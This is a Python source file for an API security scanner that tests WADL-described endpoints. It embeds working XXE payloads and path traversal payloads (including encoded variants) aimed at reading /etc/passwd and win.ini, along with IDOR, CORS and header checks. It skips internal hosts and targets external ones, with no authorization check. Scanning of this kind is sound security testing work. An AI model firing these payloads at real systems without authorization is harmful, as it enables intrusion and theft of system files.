import time
import re
from urllib.parse import urljoin
from utils.enhanced_client import EnhancedHTTPClient
from utils.display import Display

class EnhancedSecurityScanner:
    def __init__(self, base_url, endpoints, config=None):
        self.base_url = base_url
        self.endpoints = endpoints
        self.client = EnhancedHTTPClient(config)
        self.vulnerabilities = []
        self.findings = []
        
        # Configuration
        self.config = config or {
            'test_xxe': True,
            'test_idor': True,
            'test_path_traversal': True,
            'test_error_analysis': True,
            'rate_limit_delay': 0.5,
            'timeout': 10
        }
        
        # XXE payloads
        self.xxe_payloads = [
            # Basic XXE
            '''<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<request><test>&xxe;</test></request>''',
            
            # XXE with parameter entities
            '''<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe; ]>
<request><test>test</test></request>''',
            
            # Windows version
            '''<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini"> ]>
<request><test>&xxe;</test></request>''',
        ]
        
        # Error patterns for detection
        self.error_patterns = {
            'java_stacktrace': r'(java\.|javax\.|at\s+[a-zA-Z0-9.]+\()',
            'python_stacktrace': r'(Traceback|File\s+".*\.py")',
            'php_error': r'(Fatal error|Warning:|Notice:|Parse error)',
            'sql_error': r'(SQL syntax|mysql_|ORA-\d+|PostgreSQL|SQLite)',
            'path_disclosure': r'([C-Z]:\\|/usr/|/var/|/etc/|/home/)',
            'asp_error': r'(Microsoft.*Driver|ODBC|ASP\.NET)',
        }
        
        # Path traversal payloads
        self.traversal_payloads = [
            '../../../etc/passwd',
            '..\\..\\..\\windows\\win.ini',
            '....//....//....//etc/passwd',
            '..%2F..%2F..%2Fetc%2Fpasswd',
        ]
    
    def _is_internal_url(self, url):
        """Check if URL is internal/localhost"""
        internal_indicators = [
            '127.0.0.1',
            'localhost',
            '0.0.0.0',
            '::1',
            '10.',
            '172.16.',
            '192.168.'
        ]
        
        url_lower = url.lower()
        return any(indicator in url_lower for indicator in internal_indicators)
    
    def run(self):
        """Run enhanced security scan"""
        Display.section("Starting Enhanced Security Scan")
        
        total = len(self.endpoints)
        Display.info(f"Total endpoints to test: {total}")
        
        if self.config.get('verbose', False):
            Display.info("Verbose mode: ON (showing detailed request/response info)")
        
        print()
        
        for idx, ep in enumerate(self.endpoints, 1):
            self._test_endpoint_comprehensive(ep, idx, total)
            
            # Rate limiting
            if idx < total:
                time.sleep(self.config['rate_limit_delay'])
        
        self._print_summary()
    
    def _test_endpoint_comprehensive(self, endpoint, idx, total):
        """Comprehensive testing for one endpoint"""
        full_url = urljoin(self.base_url, endpoint['path']) if self.base_url else endpoint['path']
        
        Display.info(f"[{idx}/{total}] Testing: {endpoint['method']} {endpoint['path']}")
        
        # 1. Test with proper parameters
        self._test_with_parameters(endpoint, full_url)
        
        # 2. XXE Testing (if endpoint accepts XML)
        if self.config['test_xxe'] and self._accepts_xml(endpoint):
            self._test_xxe(endpoint, full_url)
        
        # 3. Path Traversal Testing
        if self.config['test_path_traversal']:
            self._test_path_traversal(endpoint, full_url)
        
        # 4. IDOR Testing (if there's ID parameter)
        if self.config['test_idor']:
            self._test_idor(endpoint, full_url)
        
        print()
    
    def _test_with_parameters(self, endpoint, base_url):
        """Test endpoint with parameters generated from WADL"""
        # Skip if base URL is localhost/internal
        if self._is_internal_url(base_url):
            if self.config.get('verbose', False):
                Display.warning("  Skipping request - internal/localhost URL detected")
            return
        
        url, headers, body = self.client.build_request_data(
            endpoint['method'],
            base_url,
            endpoint.get('params', []),
            endpoint.get('request_types', [])
        )
        
        result = self.client.request(endpoint['method'], url, headers, body)
        
        if result and 'error' not in result:
            self._analyze_response(endpoint, url, result, "Normal Request")
        elif result:
            Display.error(f"  Error: {result['error']}")
    
    def _accepts_xml(self, endpoint):
        """Check if endpoint accepts XML"""
        request_types = endpoint.get('request_types', [])
        return any('xml' in rt.lower() for rt in request_types)
    
    def _test_xxe(self, endpoint, base_url):
        """Test XXE vulnerability - CRITICAL for WADL APIs"""
        # Skip if base URL is localhost/internal
        if self._is_internal_url(base_url):
            if self.config.get('verbose', False):
                Display.warning("  Skipping XXE - internal/localhost URL")
            return
        
        if self.config.get('verbose', False):
            Display.info("  Testing XXE (XML External Entity)...")
        else:
            Display.info("  Testing XXE...")
        
        for payload_idx, payload in enumerate(self.xxe_payloads):
            if self.config.get('verbose', False):
                Display.debug(f"Trying XXE payload #{payload_idx + 1}")
            
            headers = {
                'Content-Type': 'application/xml',
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            }
            
            result = self.client.request(endpoint['method'], base_url, headers, payload)
            
            if result and 'error' not in result:
                # Check for XXE indicators
                if self._detect_xxe(result['body']):
                    self.vulnerabilities.append({
                        'type': 'XXE Vulnerability',
                        'severity': 'Critical',
                        'endpoint': f"{endpoint['method']} {base_url}",
                        'detail': f'XXE vulnerability detected - file content leaked in response (payload #{payload_idx + 1})'
                    })
                    Display.error(f"  ⚠️  XXE DETECTED with payload #{payload_idx + 1}!")
                    return
                
                # Check for blind XXE indicators
                if result['response_time'] > 3:
                    self.findings.append({
                        'type': 'Possible Blind XXE',
                        'endpoint': f"{endpoint['method']} {base_url}",
                        'detail': f'Slow response ({result["response_time"]:.2f}s) with XXE payload - possible blind XXE'
                    })
            
            # Small delay between payloads
            time.sleep(0.2)
    
    def _detect_xxe(self, response_body):
        """Detect XXE from response body"""
        if not response_body:
            return False
        
        xxe_indicators = [
            'root:',  # /etc/passwd content
            'bin/bash',
            'nologin',
            'daemon:',
            '[extensions]',  # win.ini
            '[fonts]',
            '<?xml',  # Reflected XML entities
            'ENTITY',
            'DOCTYPE',
        ]
        
        response_lower = response_body.lower()
        for indicator in xxe_indicators:
            if indicator.lower() in response_lower:
                # Additional check to avoid false positives
                if indicator in ['root:', 'bin/bash', 'nologin', 'daemon:']:
                    # These are strong indicators of /etc/passwd
                    if 'root:' in response_body or 'bin/bash' in response_body:
                        return True
                elif indicator in ['[extensions]', '[fonts]']:
                    # Windows indicators
                    return True
        
        return False
    
    def _test_path_traversal(self, endpoint, base_url):
        """Test path traversal vulnerability"""
        # Only test if path has template parameters
        if '{' not in endpoint['path']:
            return
        
        # Skip if base URL is localhost/internal
        if self._is_internal_url(base_url):
            if self.config.get('verbose', False):
                Display.warning("  Skipping Path Traversal - internal/localhost URL")
            return
        
        if self.config.get('verbose', False):
            Display.info("  Testing Path Traversal (template parameters)...")
        else:
            Display.info("  Testing Path Traversal...")
        
        for payload in self.traversal_payloads:
            if self.config.get('verbose', False):
                Display.debug(f"Trying payload: {payload}")
            
            # Build test URL
            test_url = base_url
            
            # Replace template parameters with traversal payload
            # First, try to replace specific parameters from WADL
            replaced = False
            for param in endpoint.get('params', []):
                if param.get('style') == 'template':
                    placeholder = f"{{{param['name']}}}"
                    if placeholder in test_url:
                        test_url = test_url.replace(placeholder, payload)
                        replaced = True
            
            # If no specific template params found, replace ALL {...} patterns
            # FIX: Don't use re.sub with payload that contains backslashes
            # Instead, find and replace manually
            if not replaced and '{' in test_url:
                # Find all {param} patterns
                while True:
                    start = test_url.find('{')
                    if start == -1:
                        break
                    end = test_url.find('}', start)
                    if end == -1:
                        break
                    # Replace this {param} with payload
                    test_url = test_url[:start] + payload + test_url[end+1:]
            
            result = self.client.request(endpoint['method'], test_url)
            
            if result and 'error' not in result:
                body = result.get('body', '')
                
                # Check for successful traversal
                if ('root:' in body and 'bin/bash' in body) or '[extensions]' in body:
                    self.vulnerabilities.append({
                        'type': 'Path Traversal',
                        'severity': 'High',
                        'endpoint': f"{endpoint['method']} {base_url}",
                        'detail': f'Path traversal successful with payload: {payload}'
                    })
                    Display.error(f"  ⚠️  PATH TRAVERSAL DETECTED!")
                    return
            
            time.sleep(0.2)
    
    def _test_idor(self, endpoint, base_url):
        """Test IDOR (Insecure Direct Object Reference)"""
        # Check if there are ID parameters
        id_params = [p for p in endpoint.get('params', []) 
                     if 'id' in p['name'].lower() or p['name'].lower() in ['user', 'account', 'object']]
        
        if not id_params:
            return
        
        # Skip if base URL is localhost/internal
        if self._is_internal_url(base_url):
            if self.config.get('verbose', False):
                Display.warning("  Skipping IDOR - internal/localhost URL")
            return
        
        if self.config.get('verbose', False):
            Display.info(f"  Testing IDOR (found ID parameters: {', '.join(p['name'] for p in id_params)})...")
        else:
            Display.info("  Testing IDOR...")
        
        # Test with 2 different IDs
        test_ids = ['1', '2']
        responses = []
        
        for test_id in test_ids:
            if self.config.get('verbose', False):
                Display.debug(f"Testing with ID: {test_id}")
            
            url, headers, body = self.client.build_request_data(
                endpoint['method'],
                base_url,
                endpoint.get('params', []),
                endpoint.get('request_types', [])
            )
            
            # Replace ID with test value
            for param in id_params:
                if param.get('style') == 'query':
                    # Replace in URL query
                    url = re.sub(f"{param['name']}=[^&]*", f"{param['name']}={test_id}", url)
                elif param.get('style') == 'template':
                    # Replace in path
                    url = url.replace(f"{{{param['name']}}}", test_id)
            
            result = self.client.request(endpoint['method'], url, headers, body)
            
            if result and 'error' not in result:
                responses.append((test_id, result))
            
            time.sleep(0.2)
        
        # Compare responses
        if len(responses) == 2:
            r1, r2 = responses[0][1], responses[1][1]
            
            # If both return 200 and bodies are different = possible IDOR
            if (r1['status'] == 200 and r2['status'] == 200 and 
                r1['body'] != r2['body'] and 
                len(r1['body']) > 0 and len(r2['body']) > 0):
                
                self.vulnerabilities.append({
                    'type': 'Possible IDOR',
                    'severity': 'High',
                    'endpoint': f"{endpoint['method']} {base_url}",
                    'detail': 'Different responses for different IDs - possible unauthorized access to other user data'
                })
                Display.warning(f"  ⚠️  Possible IDOR detected!")
    
    def _analyze_response(self, endpoint, url, result, test_type):
        """Enhanced response analysis"""
        status = result.get('status', 0)
        response_time = result.get('response_time', 0)
        
        # Status indicator
        if status < 400:
            status_symbol = "✓"
        elif status < 500:
            status_symbol = "⚠"
        else:
            status_symbol = "✗"
        
        Display.info(f"  [{test_type}] {status_symbol} Status: {status} ({response_time:.2f}s)")
        
        # Show response details in verbose mode
        if self.config.get('verbose', False):
            Display.debug(f"Content-Length: {result.get('content_length', 0)} bytes")
            Display.debug(f"Content-Type: {result.get('headers', {}).get('Content-Type', 'N/A')}")
            
            # Show interesting headers
            headers = result.get('headers', {})
            interesting = ['Server', 'X-Powered-By', 'X-Frame-Options', 'Access-Control-Allow-Origin']
            for h in interesting:
                if h in headers:
                    Display.debug(f"{h}: {headers[h]}")
            
            # Show body preview
            body = result.get('body', '')
            if body:
                preview = body[:200].replace('\n', ' ')
                Display.debug(f"Body Preview: {preview}...")
        
        # 1. Basic security headers
        self._check_security_headers(endpoint, url, result)
        
        # 2. Error message analysis - IMPORTANT!
        if self.config['test_error_analysis']:
            self._analyze_error_messages(endpoint, url, result)
        
        # 3. CORS check
        self._check_cors(endpoint, url, result)
        
        # 4. Auth status
        self._check_auth_status(endpoint, url, result)
        
        # 5. Server info disclosure
        self._check_server_disclosure(endpoint, url, result)
    
    def _analyze_error_messages(self, endpoint, url, result):
        """Analyze error messages for information disclosure"""
        body = result.get('body', '')
        
        if not body:
            return
        
        for error_type, pattern in self.error_patterns.items():
            if re.search(pattern, body, re.IGNORECASE | re.MULTILINE):
                self.vulnerabilities.append({
                    'type': 'Information Disclosure',
                    'severity': 'Medium',
                    'endpoint': f"{endpoint['method']} {url}",
                    'detail': f'Detected {error_type.replace("_", " ")} in response body'
                })
                Display.warning(f"  Info Disclosure: {error_type.replace('_', ' ')}")
    
    def _check_security_headers(self, endpoint, url, result):
        """Check missing security headers"""
        headers = result.get('headers', {})
        
        missing_headers = []
        
        if 'X-Frame-Options' not in headers:
            missing_headers.append('X-Frame-Options')
        
        if 'X-Content-Type-Options' not in headers:
            missing_headers.append('X-Content-Type-Options')
        
        if 'Strict-Transport-Security' not in headers and url.startswith('https'):
            self.vulnerabilities.append({
                'type': 'Missing HSTS',
                'severity': 'Low',
                'endpoint': f"{endpoint['method']} {url}",
                'detail': 'Missing Strict-Transport-Security header (HSTS)'
            })
        
        if missing_headers:
            self.findings.append({
                'type': 'Missing Security Headers',
                'endpoint': f"{endpoint['method']} {url}",
                'detail': f"Missing: {', '.join(missing_headers)}"
            })
    
    def _check_cors(self, endpoint, url, result):
        """Check CORS misconfiguration"""
        headers = result.get('headers', {})
        
        if 'Access-Control-Allow-Origin' in headers:
            cors_value = headers['Access-Control-Allow-Origin']
            if cors_value == '*':
                self.vulnerabilities.append({
                    'type': 'CORS Misconfiguration',
                    'severity': 'Medium',
                    'endpoint': f"{endpoint['method']} {url}",
                    'detail': 'Wildcard CORS policy (*) allows any origin to access resources'
                })
                Display.warning("  CORS: Wildcard (*) policy detected")
    
    def _check_auth_status(self, endpoint, url, result):
        """Check authentication status"""
        status = result.get('status', 0)
        
        if status == 401:
            self.findings.append({
                'type': 'Authentication Required',
                'endpoint': f"{endpoint['method']} {url}",
                'detail': '401 Unauthorized'
            })
        elif status == 403:
            self.findings.append({
                'type': 'Authorization Issue',
                'endpoint': f"{endpoint['method']} {url}",
                'detail': '403 Forbidden - may be bypassable with different methods or parameters'
            })
        elif status in [200, 201, 204]:
            if endpoint['method'] not in ['GET', 'HEAD', 'OPTIONS']:
                self.findings.append({
                    'type': 'Publicly Accessible',
                    'endpoint': f"{endpoint['method']} {url}",
                    'detail': f'{endpoint["method"]} request successful without authentication'
                })
    
    def _check_server_disclosure(self, endpoint, url, result):
        """Check for server/technology information disclosure"""
        headers = result.get('headers', {})
        
        disclosure_headers = ['Server', 'X-Powered-By', 'X-AspNet-Version', 'X-AspNetMvc-Version']
        found = []
        
        for header in disclosure_headers:
            if header in headers:
                found.append(f"{header}: {headers[header]}")
        
        if found:
            self.findings.append({
                'type': 'Technology Disclosure',
                'endpoint': f"{endpoint['method']} {url}",
                'detail': f"Server/technology info exposed: {', '.join(found)}"
            })
    
    def _print_summary(self):
        """Print comprehensive summary"""
        Display.section("ENHANCED SCAN SUMMARY")
        
        if self.vulnerabilities:
            # Group by severity
            critical = [v for v in self.vulnerabilities if v.get('severity') == 'Critical']
            high = [v for v in self.vulnerabilities if v.get('severity') == 'High']
            medium = [v for v in self.vulnerabilities if v.get('severity') == 'Medium']
            low = [v for v in self.vulnerabilities if v.get('severity') == 'Low']
            
            Display.error(f"VULNERABILITIES FOUND: {len(self.vulnerabilities)}")
            print()
            
            if critical:
                print("🔴 CRITICAL SEVERITY:")
                for v in critical:
                    print(f"  [{v['type']}] {v['endpoint']}")
                    print(f"    → {v['detail']}\n")
            
            if high:
                print("🟠 HIGH SEVERITY:")
                for v in high:
                    print(f"  [{v['type']}] {v['endpoint']}")
                    print(f"    → {v['detail']}\n")
            
            if medium:
                print("🟡 MEDIUM SEVERITY:")
                for v in medium:
                    print(f"  [{v['type']}] {v['endpoint']}")
                    print(f"    → {v['detail']}\n")
            
            if low:
                print("🟢 LOW SEVERITY:")
                for v in low:
                    print(f"  [{v['type']}] {v['endpoint']}")
                    print(f"    → {v['detail']}\n")
        else:
            Display.success("No critical vulnerabilities detected")
            print()
        
        if self.findings:
            Display.info(f"ADDITIONAL FINDINGS: {len(self.findings)}")
            print()
            
            # Limit output to first 15 findings
            display_findings = self.findings[:15]
            
            for f in display_findings:
                print(f"  [{f['type']}] {f['endpoint']}")
                print(f"    → {f['detail']}\n")
            
            if len(self.findings) > 15:
                print(f"  ... and {len(self.findings) - 15} more findings\n")
        
        Display.section("")
        Display.success("Enhanced scan completed!")
        Display.info(f"Total endpoints tested: {len(self.endpoints)}")
        Display.info(f"Vulnerabilities: {len(self.vulnerabilities)}")
        Display.info(f"Findings: {len(self.findings)}")
        print()